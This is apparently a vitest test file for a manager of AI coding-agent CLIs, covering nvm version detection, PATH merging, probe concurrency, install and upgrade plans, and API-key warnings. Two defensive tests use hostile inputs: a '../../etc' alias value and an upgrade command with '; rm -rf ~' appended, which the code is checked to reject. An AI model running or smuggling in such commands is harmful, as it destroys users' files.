    // node、stable 就是最新版；system 用的是系统的 Node
    for (const target of ["node", "stable", "system"]) {
      expect(dirsOf(installed, { default: target })).toEqual(newest);
    }
    // 没有 default、指向没装的版本、绕成环、写法不对、想跳出 alias 目录
    expect(dirsOf(installed)).toEqual(newest);
    expect(dirsOf(installed, { default: "18" })).toEqual(newest);
    expect(dirsOf(installed, { default: "a", a: "b", b: "a" })).toEqual(newest);
    expect(dirsOf(installed, { default: "0x14" })).toEqual(newest);
    expect(dirsOf(installed, { default: "020" })).toEqual(newest);
    expect(dirsOf(installed, { default: "../../etc" })).toEqual(newest);
  });

  it("returns nothing when nvm isn't installed", () => {
    expect(dirsOf([])).toEqual([]);
  });

  it("detects and launches the default version's CLI when the login shell gives no PATH", async () => {
    const { root, bin, script } = sandbox();
    // 三个版本：v18（最旧，按目录名排在最前）、v22（default，装了 claude）、v24（最新，刚装还没装 CLI）
    const old = bin(".nvm/versions/node/v18.20.0/bin");
    const preferred = bin(".nvm/versions/node/v22.12.0/bin");
    bin(".nvm/versions/node/v24.1.0/bin");
    script(old, "claude", 'echo "1.0.0 (Claude Code)"');
    script(preferred, "claude", 'echo "2.1.0 (Claude Code)"');
    mkdirSync(path.join(root, ".nvm", "alias"), { recursive: true });
    writeFileSync(path.join(root, ".nvm", "alias", "default"), "22\n");
    const clis = new AgentCliManager({
      platform: "darwin",
      home: root,
      env: { PATH: "/usr/bin:/bin" },
      // 登录 shell 超时、GUI 拉起：读不到 PATH
      loginPath: async () => undefined,
      // 兜底目录里还有 /opt/homebrew/bin 这些：只认沙箱里的，不去跑这台电脑上真装的 CLI
      isExecutable: (file) => file.startsWith(root) && executable(file),
      fetchJson: async () => undefined,
    });
    const nvmDirs = (await clis.commandPath())!
      .split(":")
      .filter((dir) => dir.startsWith(path.join(root, ".nvm")));
    expect(nvmDirs).toEqual([preferred, path.join(root, ".nvm/versions/node/v24.1.0/bin"), old]);
    // 检测和拉起说的是同一个：default 那个版本里的 claude
    const claude = (await clis.list()).find((item) => item.tool === "claude")!;
    expect(claude).toMatchObject({ status: "ok", version: "2.1.0" });
    expect((await clis.launchTargets()).claude?.path).toBe(path.join(preferred, "claude"));
  });

  it("honours NVM_DIR when it is set", async () => {
    const { root, bin, script } = sandbox();
    const dir = bin("xdg/nvm/versions/node/v22.12.0/bin");
    script(dir, "codex", 'echo "codex-cli 0.170.0"');
    const clis = new AgentCliManager({
      platform: "darwin",
      home: path.join(root, "home"),
      env: { PATH: "/usr/bin:/bin", NVM_DIR: path.join(root, "xdg/nvm") },
      loginPath: async () => undefined,
      fetchJson: async () => undefined,
    });
    expect((await clis.commandPath())!.split(":")).toContain(dir);
  });
});

describe("AgentCliManager launch target", () => {
  it("is the first install in the order agents look the command up, even if a later one runs", async () => {
    const { bin, script } = sandbox();
    // 登录 PATH 上没有，兜底目录里有两处：拉起时找到的是排第一的那个坏的
    const first = bin("first");
    const second = bin("second");
    script(first, "codex", 'echo "env: node: No such file or directory" >&2; exit 127');
    script(second, "codex", 'echo "codex-cli 0.170.0"');
    const { clis } = manager({ loginPath: "", extraDirs: [first, second] });
    const codex = (await clis.list()).find((item) => item.tool === "codex")!;
    expect(codex).toMatchObject({ status: "broken", version: null, conflict: true });
    const target = (await clis.launchTargets()).codex!;
    expect(target).toMatchObject({ path: path.join(first, "codex"), runnable: false });
    expect(target.error).toContain("No such file or directory");
    // 命令 PATH 里它也排在前面
    const dirsOnPath = (await clis.commandPath())!.split(":");
    expect(dirsOnPath.indexOf(first)).toBeLessThan(dirsOnPath.indexOf(second));
  });

  it("runs --version on the same PATH agents launch with, so a CLI finds node in another fallback dir", async () => {
    const { bin, script } = sandbox();
    // 读不到登录 PATH（GUI 拉起）：npm 全局装的 codex 在一个兜底目录，`#!/usr/bin/env node` 要的 node 在另一个
    const npmGlobal = bin(".npm-global/bin");
    const usrLocal = bin("usr-local/bin");
    script(usrLocal, "fake-node", "exit 0");
    script(
      npmGlobal,
      "codex",
      'command -v fake-node >/dev/null || { echo "env: fake-node: No such file or directory" >&2; exit 127; }\necho "codex-cli 0.170.0"',
    );
    const { clis } = manager({ loginPath: "/usr/bin:/bin", extraDirs: [npmGlobal, usrLocal] });
    // Agent 拉起时的 PATH 里两个都有，起得来；检测也要说能跑
    expect((await clis.commandPath())!.split(":")).toEqual(
      expect.arrayContaining([npmGlobal, usrLocal]),
    );
    expect((await clis.launchTargets()).codex).toMatchObject({
      runnable: true,
      version: "0.170.0",
    });
  });

  it("leaves CLIs that aren't installed out", async () => {
    const { bin, script } = sandbox();
    const dir = bin("native");
    script(dir, "claude", 'echo "2.1.0 (Claude Code)"');
    const { clis } = manager({ loginPath: dir });
    const targets = await clis.launchTargets();
    expect(Object.keys(targets)).toEqual(["claude"]);
    expect(targets.claude).toMatchObject({ runnable: true, version: "2.1.0", pathDefault: true });
  });
});

describe("AgentCliManager probe concurrency", () => {
  /** 记录同时在跑的 `--version` 有几个；每个停一会儿再结束 */
  const countingProbe = () => {
    const state = { running: 0, peak: 0, calls: 0 };
    const runProbe: RunProbe = async (_command, args) => {
      if (args.at(-1) !== "--version") return { code: 0, stdout: "", stderr: "" };
      state.calls += 1;
      state.running += 1;
      state.peak = Math.max(state.peak, state.running);
      await new Promise((resolve) => setTimeout(resolve, 15));
      state.running -= 1;
      return { code: 0, stdout: "1.2.3\n", stderr: "" };
    };
    return { state, runProbe };
  };

  it("runs at most three --version probes at once across all CLIs", async () => {
    const { state, runProbe } = countingProbe();
    const clis = new AgentCliManager({
      platform: "darwin",
      home: "/nonexistent-home",
      env: { PATH: "/usr/bin:/bin" },
      loginPath: async () => "/opt/clis",
      extraDirs: [],
      // 全都装了
      isExecutable: (file) => file.startsWith("/opt/clis/"),
      realpath: (file) => file,
      runProbe,
      fetchJson: async () => undefined,
    });
    const list = await clis.list(true);
    const all = AGENT_CLI_TOOLS.length;
    expect(list.filter((item) => item.status === "ok")).toHaveLength(all);
    expect(state.calls).toBe(all);
    expect(state.peak).toBe(3);
  });

  it("can be lowered", async () => {
    const { state, runProbe } = countingProbe();
    const clis = new AgentCliManager({
      platform: "darwin",
      home: "/nonexistent-home",
      env: { PATH: "/usr/bin:/bin" },
      loginPath: async () => "/opt/clis",
      extraDirs: [],
      isExecutable: (file) => file.startsWith("/opt/clis/"),
      realpath: (file) => file,
      runProbe,
      fetchJson: async () => undefined,
      probeConcurrency: 1,
    });
    await clis.launchTargets();
    expect(state.calls).toBe(AGENT_CLI_TOOLS.length);
    expect(state.peak).toBe(1);
  });
});

describe("AgentCliManager without an npm package (agy)", () => {
  it("never asks the npm registry about agy, leaves latest unknown and still offers its own update", async () => {
    const { bin, script } = sandbox();
    const dir = bin("native");
    const agy = script(dir, "agy", 'echo "1.5.14"');
    script(dir, "gemini", 'echo "0.70.0"');
    const { clis, fetchJson } = manager({
      loginPath: dir,
      latest: { "@google/gemini-cli": "0.71.0" },
    });
    const list = await clis.list();
    expect(list.find((item) => item.tool === "agy")).toMatchObject({
      name: "Antigravity CLI",
      package: "",
      status: "ok",
      version: "1.5.14",
      latest: null,
      updateAvailable: false,
      plan: {
        kind: "anchored",
        command: `${shellQuote(agy)} update || ${installerCommand("agy")}`,
      },
    });
    expect(list.find((item) => item.tool === "gemini")).toMatchObject({
      name: "Gemini CLI",
      package: "@google/gemini-cli",
      version: "0.70.0",
      latest: "0.71.0",
      updateAvailable: true,
    });
    const urls = fetchJson.mock.calls.map(([url]) => url);
    expect(urls.some((url) => url.includes("gemini-cli"))).toBe(true);
    expect(urls.filter((url) => /agy|undefined|\/-\/package\/\/|org\/\//.test(url))).toEqual([]);
  });

  it("plans the official installer for a missing agy and warns when ~/.local/bin isn't on PATH", async () => {
    const { bin, script } = sandbox();
    const nodeBin = bin("node/bin");
    script(nodeBin, "npm", "exit 0");
    const { clis, fetchJson } = manager({ loginPath: nodeBin });
    const agy = (await clis.list()).find((item) => item.tool === "agy")!;
    expect(agy).toMatchObject({
      status: "notInstalled",
      latest: null,
      plan: { kind: "anchored", command: installerCommand("agy") },
      binNotOnPath: path.join("/nonexistent-home", ".local/bin"),
    });
    expect(agy.nodeGap).toBeUndefined();
    expect(fetchJson.mock.calls.filter(([url]) => /agy|undefined/.test(url))).toEqual([]);
  });
});

describe("AgentCliManager built-in Bee", () => {
  it("lists the built-in Bee first without looking for a pi command, asking npm or offering install/upgrade", async () => {
    const { bin, script } = sandbox();
    const dir = bin("native");
    // 用户自己装的 pi 命令和内置的 Bee 无关
    script(dir, "pi", 'echo "0.1.0"');
    const fetchJson = vi.fn(async (url: string) => ({ latest: url ? "9.9.9" : null }));
    const build = (
      status: () => Promise<{
        version: string | null;
        nodeGap?: { required: string; current: string };
      }>,
    ) =>
      new AgentCliManager({
        platform: "darwin",
        home: "/nonexistent-home",
        env: { PATH: dir, HOME: "/nonexistent-home" },
        loginPath: async () => dir,
        extraDirs: [],
        fetchJson,
        builtinBee: status,
      });
    const clis = build(async () => ({ version: "1.8.0" }));
    const list = await clis.list();
    expect(list[0]).toEqual({
      tool: "bee",
      name: "Bee",
      package: "",
      status: "ok",
      version: "1.8.0",
      installations: [],
      conflict: false,
      latest: null,
      updateAvailable: false,
      builtin: true,
    });
    expect(list.filter((item) => item.tool === "bee")).toHaveLength(1);
    expect(list.some((item) => (item.tool as string) === "pi")).toBe(false);
    // 用户自己装的 pi 是另一项（picli，查的是 pi 的 npm 包）；Bee 这一项不查 npm、不找 pi 命令
    expect(list.find((item) => item.tool === "picli")).toMatchObject({
      name: "pi",
      package: "@earendil-works/pi-coding-agent",
    });
    expect(list.find((item) => item.tool === "picli")?.builtin).toBeUndefined();
    await expect(clis.start("bee", "upgrade", "anything")).rejects.toMatchObject({
      code: "AGENT_CLI_NOT_UPGRADABLE",
    });
    await expect(clis.start("bee", "install", "anything")).rejects.toMatchObject({
      code: "AGENT_CLI_NOT_INSTALLABLE",
    });

    // 跑 Agent 的 Node 太旧：照样列出来，标成跑不起来并带上差多少
    const old = await build(async () => ({
      version: "1.8.0",
      nodeGap: { required: "22.19.0", current: "20.11.0" },
    })).list();
    expect(old[0]).toMatchObject({
      status: "broken",
      nodeGap: { required: "22.19.0", current: "20.11.0" },
    });
    // 没有本机 Agent（沙箱预览）时不列 Bee
    expect(
      (await manager({ loginPath: dir }).clis.list()).some((item) => item.tool === "bee"),
    ).toBe(false);
  });
});

describe("AgentCliManager grok", () => {
  it("plans the official script with npm as fallback and warns when ~/.grok/bin isn't on PATH", async () => {
    const { bin, script } = sandbox();
    const nodeBin = bin("node/bin");
    const npm = script(nodeBin, "npm", "exit 0");
    const { clis } = manager({ loginPath: nodeBin, latest: { "@xai-official/grok": "1.0.98" } });
    const grok = (await clis.list()).find((item) => item.tool === "grok")!;
    expect(grok).toMatchObject({
      name: "Grok Build",
      package: "@xai-official/grok",
      status: "notInstalled",
      latest: "1.0.98",
      plan: {
        kind: "anchored",
        command: `${installerCommand("grok")} || ${shellQuote(npm)} i -g @xai-official/grok@latest --ignore-scripts=false --include=optional --allow-scripts=@xai-official/grok`,
      },
      binNotOnPath: path.join("/nonexistent-home", ".grok/bin"),
    });
    // 官方脚本装的是原生程序，不看 Node 版本
    expect(grok.nodeGap).toBeUndefined();
  });
});

describe("AgentCliManager Qoder, Kimi Code and dsh", () => {
  it("finds Qoder under its own command names and plans the right installers", async () => {
    const { bin, script } = sandbox();
    const nodeBin = bin("node/bin");
    const npm = script(nodeBin, "npm", "exit 0");
    const local = bin(".local/bin");
    script(local, "qodercli", 'echo "1.1.106"');
    const { clis } = manager({
      loginPath: `${local}:${nodeBin}`,
      latest: {
        "@qoder-ai/qodercli": "1.1.106",
        "@qodercn-ai/qoderclicn": "1.1.106",
        "@moonshot-ai/kimi-code": "2.9.0",
        "@deepseek-ai/dsh": "0.2.2-rc.5",
      },
    });
    const list = await clis.list();
    const find = (tool: string) => list.find((item) => item.tool === tool)!;
    // 国际版的命令叫 qodercli：按命令名找到；国内版（qoderclicn）没装
    expect(find("qoder")).toMatchObject({
      name: "Qoder CLI",
      status: "ok",
      version: "1.1.106",
      installations: [{ path: path.join(local, "qodercli") }],
    });
    expect(find("qodercn")).toMatchObject({
      status: "notInstalled",
      plan: {
        kind: "anchored",
        command: `${installerCommand("qodercn")} || ${shellQuote(npm)} i -g @qodercn-ai/qoderclicn@latest`,
      },
    });
    expect(find("kimi")).toMatchObject({
      status: "notInstalled",
      plan: {
        kind: "anchored",
        command: `${installerCommand("kimi")} || ${shellQuote(npm)} i -g @moonshot-ai/kimi-code@latest`,
      },
      binNotOnPath: path.join("/nonexistent-home", ".kimi-code/bin"),
    });
    // dsh 只在 npm 上
    expect(find("dsh")).toMatchObject({
      status: "notInstalled",
      latest: "0.2.2-rc.5",
      plan: { kind: "anchored", command: `${shellQuote(npm)} i -g @deepseek-ai/dsh@latest` },
    });
  });
});

it("checks Hermes ACP dependencies even when the base CLI runs", async () => {
  const { bin, script } = sandbox();
  const local = bin(".local/bin");
  script(
    local,
    "hermes",
    'if [ "$*" = "acp --check" ]; then echo "missing ACP" >&2; exit 1; fi; echo "Hermes 1.0.0"',
  );
  script(local, "mcode", 'echo "0.8.4"');
  const { clis } = manager({ loginPath: local });
  const list = await clis.list();
  expect(list.find((item) => item.tool === "hermes")?.installations[0]).toMatchObject({
    runnable: false,
    error: expect.stringContaining("missing ACP"),
  });
  expect(list.find((item) => item.tool === "mcode")).toMatchObject({
    status: "ok",
    version: "0.8.4",
  });
});

describe("AgentCliManager minimum versions", () => {
  it("flags a CLI older than Hive can drive and offers the upgrade even when npm has nothing newer", async () => {
    const { bin, script } = sandbox();
    const nodeBin = bin("node/bin");
    script(nodeBin, "npm", "exit 0");
    const local = bin(".local/bin");
    script(local, "kimi", 'echo "kimi, version 2.4.1"');
    script(local, "kiro-cli", 'echo "kiro-cli 3.8.2"');
    script(local, "qwen", 'echo "0.15.11"');
    const { clis } = manager({
      loginPath: `${local}:${nodeBin}`,
      latest: { "@moonshot-ai/kimi-code": "2.4.1", "@qwen-code/qwen-code": "0.29.4" },
    });
    const list = await clis.list();
    const find = (tool: string) => list.find((item) => item.tool === tool)!;
    expect(find("kimi")).toMatchObject({
      status: "ok",
      version: "2.4.1",
      latest: "2.4.1",
      tooOld: { required: "2.5.0", current: "2.4.1" },
      updateAvailable: true,
    });
    expect(find("qwen")).toMatchObject({
      tooOld: { required: "0.16.0", current: "0.15.11" },
      updateAvailable: true,
    });
    // 够新的不标；没装的不标
    expect(find("kiro")).toMatchObject({ status: "ok", version: "3.8.2" });
    expect(find("kiro").tooOld).toBeUndefined();
    expect(find("codebuddy")).toMatchObject({ status: "notInstalled" });
    expect(find("codebuddy").tooOld).toBeUndefined();
  });
});

describe("AgentCliManager command PATH for local agents", () => {
  it("puts the fallback dirs after the login PATH, deduped, in the order detection scans them", async () => {
    const { bin } = sandbox();
    const kimi = bin(".kimi-code/bin");
    const grok = bin(".grok/bin");
    const { clis } = manager({
      loginPath: `/opt/homebrew/bin:${grok}:/usr/bin`,
      extraDirs: [kimi, "/opt/homebrew/bin", grok, "relative/bin"],
    });
    // 登录 PATH（再接本进程的 /usr/bin:/bin）在前，兜底目录里没出现过的按序接在后面，相对路径丢掉
    expect(await clis.commandPath()).toBe(`/opt/homebrew/bin:${grok}:/usr/bin:/bin:${kimi}`);
  });

  it("leaves Windows on the Server's own PATH", async () => {
    const clis = new AgentCliManager({
      platform: "win32",
      home: "C:\\Users\\rd",
      env: { Path: "C:\\Windows\\system32" },
      loginPath: async () => undefined,
      extraDirs: ["C:\\Users\\rd\\.kimi-code\\bin"],
    });
    expect(await clis.commandPath()).toBeUndefined();
  });

  it("a CLI only in a fallback dir is installed in 接入 Agent too, and agents start with that dir on PATH", async () => {
    const { bin, script } = sandbox();
    // 官方脚本装的 Kimi Code：在 ~/.kimi-code/bin，只写进了 .zshrc 的 PATH，Server 自己的 PATH 里没有
    const kimiDir = bin(".kimi-code/bin");
    script(kimiDir, "kimi", 'echo "kimi, version 2.9.0"');
    // Server 自己的 PATH：GUI 拉起、或者在装 Kimi 之前就起来的 Server 都是这样
    vi.stubEnv("PATH", "/usr/bin:/bin");
    const { clis } = manager({ loginPath: "/usr/bin:/bin", extraDirs: [kimiDir] });
    const remoteDir = mkdtempSync(path.join(tmpdir(), "hive-clis-remote-"));
    dirs.push(remoteDir);
    const joinEnvs: NodeJS.ProcessEnv[] = [];
    const spawn = vi.fn<SpawnAgent>(() => {
      const exits: Array<(code: number | null) => void> = [];
      return {
        pid: 4242,
        onOutput: () => undefined,
        onExit: (listener) => void exits.push(listener),
        // 关 Server 时停掉它：立即退出
        kill: () => exits.forEach((listener) => listener(0)),
      };
    });
    const beeStatus = new BeeStatusProbe(undefined);
    vi.spyOn(beeStatus, "status").mockResolvedValue({ version: null, node: null });
    const app = await buildApp({
      databasePath: ":memory:",
      token: "join-token",
      staticDir: "/definitely-not-present",
      agentClis: clis,
      remoteJoins: {
        dir: remoteDir,
        runJoinCli: async (_command, _args, env) => {
          joinEnvs.push(env);
          return { ok: false, message: "test" };
        },
      },
      // 不注入 probe：用真的 defaultProbe 去跑 kimi --version
      localAgents: {
        cli: { command: "/usr/bin/node", args: ["cli.js"] },
        serverUrl: "http://127.0.0.1:8787",
        spawn,
        beeStatus,
      },
    });
    try {
      const localSecret = (app as unknown as { localSecret: string }).localSecret;
      const session = (
        await app.inject({
          method: "GET",
          url: "/api/local/session",
          headers: { "x-hive-owner": localSecret },
        })
      ).json() as {
        ownerToken: string;
      };
      const owner = { "x-hive-owner": session.ownerToken };
      // 设置里的「Agent 运行时」
      const list = (
        await app.inject({ method: "GET", url: "/api/local/agent-clis", headers: owner })
      ).json() as { tools: Array<{ tool: string; status: string; version: string | null }> };
      expect(list.tools.find((item) => item.tool === "kimi")).toMatchObject({
        status: "ok",
        version: "2.9.0",
      });
      // 「接入 Agent」：两处说法一致
      const providers = (
        await app.inject({ method: "GET", url: "/api/local/providers", headers: owner })
      ).json().providers as Array<{ provider: string; installed: boolean; version: string | null }>;
      const kimi = providers.find((item) => item.provider === "kimi");
      expect(kimi?.installed).toBe(true);
      expect(kimi?.version).toContain("2.9.0");
      expect(providers.find((item) => item.provider === "codex")?.installed).toBe(false);

      // 起一个 Kimi 本机 Agent：子进程的 PATH 是合并后的那份，Bridge 按它找得到 kimi
      const created = await app.inject({
        method: "POST",
        url: "/api/local/agents",
        headers: owner,
        payload: { provider: "kimi", name: "rd-kimi", access: "read-only" },
      });
      expect(created.statusCode).toBe(201);
      await vi.waitFor(() => expect(spawn).toHaveBeenCalledTimes(1));
      const env = spawn.mock.calls[0]![2].env;
      expect(env.PATH).toBe(await clis.commandPath());
      expect(env.PATH?.split(":")).toContain(kimiDir);
      expect(env.HIVE_AGENT_TOKEN).toBeTruthy();

      // 带 Agent 进别人的房间也一样
      await app.inject({
        method: "POST",
        url: "/api/local/remote-joins",
        headers: owner,
        payload: {
          server: "http://10.0.0.2:8787",
          name: "rd-kimi-away",
          token: "t",
          runtime: "kimi",
          access: "read-only",
        },
      });
      expect(joinEnvs).toHaveLength(1);
      expect(joinEnvs[0]!.PATH?.split(":")).toContain(kimiDir);
    } finally {
      await app.close();
      vi.unstubAllEnvs();
    }
  });
});

describe("broken CLIs and API key billing, same in 接入 Agent and Agent 运行时", () => {
  async function setup(options: { claudeSettings?: string } = {}) {
    const { root, bin, script } = sandbox();
    const dir = bin("native");
    // 坏掉的 asdf 垫片：找得到，跑 --version 退出码 126
    script(dir, "codex", 'echo "No version is set for command codex" >&2; exit 126');
    script(dir, "claude", 'echo "2.1.0 (Claude Code)"');
    const claudeDir = bin(".claude");
    if (options.claudeSettings)
      writeFileSync(path.join(claudeDir, "settings.json"), options.claudeSettings);
    const { clis } = manager({ loginPath: dir });
    const beeStatus = new BeeStatusProbe(undefined);
    vi.spyOn(beeStatus, "status").mockResolvedValue({ version: null, node: null });
    const app = await buildApp({
      databasePath: ":memory:",
      token: "join-token",
      staticDir: "/definitely-not-present",
      agentClis: clis,
      runtimeCredentials: new RuntimeCredentialStore({ home: root, claudeDir, env: {} }),
      localAgents: {
        cli: { command: "/usr/bin/node", args: ["cli.js"] },
        serverUrl: "http://127.0.0.1:8787",
        spawn: vi.fn<SpawnAgent>(),
        beeStatus,
        // 有「Agent 运行时」那份检测就不该再按命令名探测
        probe: async () => {
          throw new Error("probed by name");
        },
      },
    });
    const localSecret = (app as unknown as { localSecret: string }).localSecret;
    const session = (
      await app.inject({
        method: "GET",
        url: "/api/local/session",
        headers: { "x-hive-owner": localSecret },
      })
    ).json() as {
      ownerToken: string;
    };
    const owner = { "x-hive-owner": session.ownerToken };
    const get = async <T>(url: string) =>
      (await app.inject({ method: "GET", url, headers: owner })).json() as T;
    return {
      app,
      dir,
      tools: () =>
        get<{ tools: Array<AgentCliInfo & { apiKeyEnv?: string }> }>("/api/local/agent-clis").then(
          (body) => body.tools,
        ),
      providers: () =>
        get<{ providers: LocalProviderInfo[] }>("/api/local/providers").then(
          (body) => body.providers,
        ),
    };
  }

  // 跑测试的终端里可能就有这些（比如走网关的 ANTHROPIC_AUTH_TOKEN）：先清掉，每条测试自己设
  beforeEach(() => {
    for (const name of [
      "ANTHROPIC_API_KEY",
      "ANTHROPIC_AUTH_TOKEN",
      "CLAUDE_CODE_USE_BEDROCK",
      "CLAUDE_CODE_USE_VERTEX",
      "CLAUDE_CODE_USE_FOUNDRY",
    ]) {
      vi.stubEnv(name, "");
    }
  });
  afterEach(() => vi.unstubAllEnvs());

  it("says where the CLI was found and why --version failed, and doesn't offer it as usable", async () => {
    const { app, dir, tools, providers } = await setup();
    try {
      const codex = (await tools()).find((item) => item.tool === "codex")!;
      expect(codex.status).toBe("broken");
      expect(codex.installations[0]).toMatchObject({
        path: path.join(dir, "codex"),
        runnable: false,
      });
      expect(codex.installations[0]!.error).toContain("No version is set for command codex");
      const probed = (await providers()).find((item) => item.provider === "codex")!;
      expect(probed).toEqual({
        provider: "codex",
        command: "codex",
        installed: false,
        version: null,
        path: path.join(dir, "codex"),
        error: codex.installations[0]!.error,
      });
      // 没装的照旧只是没装
      expect((await providers()).find((item) => item.provider === "gemini")).toEqual({
        provider: "gemini",
        command: "gemini",
        installed: false,
        version: null,
      });
      expect((await providers()).find((item) => item.provider === "claude")).toMatchObject({
        installed: true,
        version: "2.1.0",
        path: path.join(dir, "claude"),
      });
    } finally {
      await app.close();
    }
  });

  it("warns that Claude Code bills the API key in the environment, unless a key is configured", async () => {
    vi.stubEnv("ANTHROPIC_API_KEY", "sk-ant-test");
    const plain = await setup();
    try {
      expect((await plain.tools()).find((item) => item.tool === "claude")?.apiKeyEnv).toBe(
        "ANTHROPIC_API_KEY",
      );
      expect((await plain.providers()).find((item) => item.provider === "claude")?.apiKeyEnv).toBe(
        "ANTHROPIC_API_KEY",
      );
      // 只说 Claude Code
      expect((await plain.tools()).find((item) => item.tool === "codex")).not.toHaveProperty(
        "apiKeyEnv",
      );
    } finally {
      await plain.app.close();
    }
    // 运行时配置里自己填了 key：用的是填的那个，不提示
    const configured = await setup({
      claudeSettings: '{ "env": { "ANTHROPIC_AUTH_TOKEN": "sk-gateway" } }',
    });
    try {
      expect((await configured.tools()).find((item) => item.tool === "claude")).not.toHaveProperty(
        "apiKeyEnv",
      );
      expect(
        (await configured.providers()).find((item) => item.provider === "claude"),
      ).not.toHaveProperty("apiKeyEnv");
    } finally {
      await configured.app.close();
    }
  });

  it("doesn't warn when the environment has no API key", async () => {
    const { app, tools } = await setup();
    try {
      expect((await tools()).find((item) => item.tool === "claude")).not.toHaveProperty(
        "apiKeyEnv",
      );
    } finally {
      await app.close();
    }
  });
});

describe("AgentCliManager upgrade", () => {
  it("leaves app-owned CLIs to their host apps, including symlinks in Homebrew bin", async () => {
    const codex =
      "/Applications/ChatGPT.app/Contents/Resources/codex-cli/CodexCLI.app/Contents/MacOS/codex";
    const dsh = "/Applications/DeepSeek Harness.app/Contents/Resources/runtime/cli/bin/dsh";
    const link = "/opt/homebrew/bin/dsh";
    const fetchJson = vi.fn(async (url: string) => ({ latest: "99.0.0", url }));
    const clis = new AgentCliManager({
      platform: "darwin",
      home: "/nonexistent",
      env: { PATH: "/usr/bin" },
      loginPath: async () => "/opt/homebrew/bin:" + path.dirname(codex),
      extraDirs: [],
      isExecutable: (file) => [codex, link].includes(file),
      realpath: (file) => (file === link ? dsh : file),
      runProbe: async () => ({ code: 0, stdout: "0.178.0-alpha.5", stderr: "" }),
      fetchJson,
    });
    const list = await clis.list();
    for (const tool of ["codex", "dsh"] as const) {
      const info = list.find((i) => i.tool === tool)!;
      expect(info.installations[0]).toMatchObject({
        source: "app",
        realPath: tool === "codex" ? codex : dsh,
      });
      expect(info).toMatchObject({
        status: "ok",
        latest: null,
        updateAvailable: false,
        plan: { kind: "manual" },
      });
      await expect(clis.start(tool, "upgrade", "stale")).rejects.toMatchObject({
        code: "AGENT_CLI_NOT_UPGRADABLE",
      });
    }
    expect(
      fetchJson.mock.calls.some(([url]) => /(@openai%2fcodex|@deepseek-ai%2fdsh)/i.test(url)),
    ).toBe(false);
  });

  async function setup(
    options: {
      upgradeTimeoutMs?: number;
      stallMs?: number;
      maxConcurrent?: number;
      env?: NodeJS.ProcessEnv;
      downloadActivity?: () => string;
      activityPollMs?: number;
      maxAttempts?: number;
      customPrefix?: boolean;
    } = {},
  ) {
    const { bin, script } = sandbox();
    const prefix = options.customPrefix ? "custom-prefix" : ".nvm/versions/node/v22.1.0";
    const nvm = bin(`${prefix}/bin`);
    const pkg = bin(`${prefix}/lib/node_modules/@openai/codex/bin`);
    const real = script(pkg, "codex.js", 'echo "codex-cli 0.160.0"');
    symlinkSync(real, path.join(nvm, "codex"));
    // 再装两个 npm 包：并发、排队用
    for (const [name, pkgName, version] of [
      ["gemini", "@google/gemini-cli", "0.70.0"],
      ["copilot", "@github/copilot", "1.0.1"],
    ] as const) {
      const dir = bin(`${prefix}/lib/node_modules/${pkgName}/bin`);
      symlinkSync(script(dir, `${name}.js`, `echo "${version}"`), path.join(nvm, name));
    }
    script(nvm, "npm", "exit 0");
    const children: FakeUpgrade[] = [];
    const spawn = vi.fn<SpawnUpgrade>(() => {
      const child = new FakeUpgrade();
      children.push(child);
      return child;
    });
    const made = manager({
      loginPath: nvm,
      latest: {
        "@openai/codex": "0.170.0",
        "@google/gemini-cli": "0.71.0",
        "@github/copilot": "1.1.0",
      },
      spawn,
      ...options,
    });
    const list = await made.clis.list();
    const planOf = (tool: string) =>
      (list.find((item) => item.tool === tool)!.plan as { command: string }).command;
    const command = planOf("codex");
    const bump = () => script(pkg, "codex.js", 'echo "codex-cli 0.170.0"');
    return { ...made, spawn, children, command, bump, nvm, planOf, real };
  }

  it("runs only the confirmed command, one at a time, with throttled single-line progress", async () => {
    const { clis, spawn, children, command, bump, nvm } = await setup();
    expect(command).toBe(
      `PATH=${shellQuote(nvm)}:"$PATH" ${shellQuote(`${nvm}/npm`)} i -g @openai/codex@latest`,
    );
    await expect(clis.upgrade("codex", `${command}; rm -rf ~`)).rejects.toMatchObject({
      code: "AGENT_CLI_PLAN_CHANGED",
    });
    expect(spawn).not.toHaveBeenCalled();

    const job = await clis.upgrade("codex", command);
    expect(job).toMatchObject({ state: "running", command, versionBefore: "0.160.0" });
    expect(spawn).toHaveBeenCalledWith(
      command,
      expect.objectContaining({ PATH: `${nvm}:/usr/bin:/bin` }),
    );
    // 同一个 CLI 同时只有一个任务；别的 CLI 不受影响（这里 claude 没装，按「不能升级」拒绝）
    await expect(clis.upgrade("codex", command)).rejects.toMatchObject({ code: "AGENT_CLI_BUSY" });
    await expect(clis.upgrade("claude", "x")).rejects.toMatchObject({
      code: "AGENT_CLI_NOT_UPGRADABLE",
    });

    const child = children[0]!;
    child.write("npm http fetch GET 200 https://registry.npmjs.org/@openai%2fcodex 12ms\n");
    expect(clis.job(job.id)!.progress).toContain("npm http fetch");
    child.write("\u001b[1mreify\u001b[0m: timing\rchanged 2 packages\n");
    // 150ms 内的新行先攒着
    expect(clis.job(job.id)!.progress).toContain("npm http fetch");
    await new Promise((resolve) => setTimeout(resolve, 200));
    expect(clis.job(job.id)!.progress).toBe("changed 2 packages");

    bump();
    child.exit(0);
    await vi.waitFor(() => expect(clis.job(job.id)).toMatchObject({ versionAfter: "0.170.0" }));
    expect(clis.job(job.id)).toMatchObject({ state: "succeeded" });
    expect(clis.current()?.id).toBe(job.id);
    // 升完是最新版，再点就拒绝
    await expect(clis.upgrade("codex", command)).rejects.toMatchObject({
      code: "AGENT_CLI_UP_TO_DATE",
    });
  });

  it("reports the last lines of output when the command fails, then frees the lock", async () => {
    const { clis, children, command } = await setup();
    const job = await clis.upgrade("codex", command);
    const child = children[0]!;
    child.write(
      Array.from({ length: 12 }, (_, i) => `line ${i}`).join("\n") +
        "\nnpm error code EACCES\nnpm error path /usr/local/lib/node_modules\n",
    );
    child.exit(243);
    const failed = clis.job(job.id)!;
    expect(failed).toMatchObject({
      state: "failed",
      reasonText: { key: "error.agentCli.exitCode", params: { code: "243" } },
    });
    expect(failed.error!.split("\n")).toHaveLength(8);
    expect(failed.error).toContain("npm error code EACCES");
    expect(failed.error).not.toContain("line 5");
    // 失败后可以重试
    await expect(clis.upgrade("codex", command)).resolves.toMatchObject({ state: "running" });
  });

  it("doesn't report success when the version didn't change", async () => {
    const { clis, children, command } = await setup();
    const job = await clis.upgrade("codex", command);
    children[0]!.write("Update ran successfully\n");
    children[0]!.exit(0);
    // 核对版本期间仍算进行中，锁不放
    expect(clis.job(job.id)?.state).toBe("running");
    await expect(clis.upgrade("codex", command)).rejects.toMatchObject({ code: "AGENT_CLI_BUSY" });
    await vi.waitFor(() => expect(clis.job(job.id)?.state).toBe("failed"));
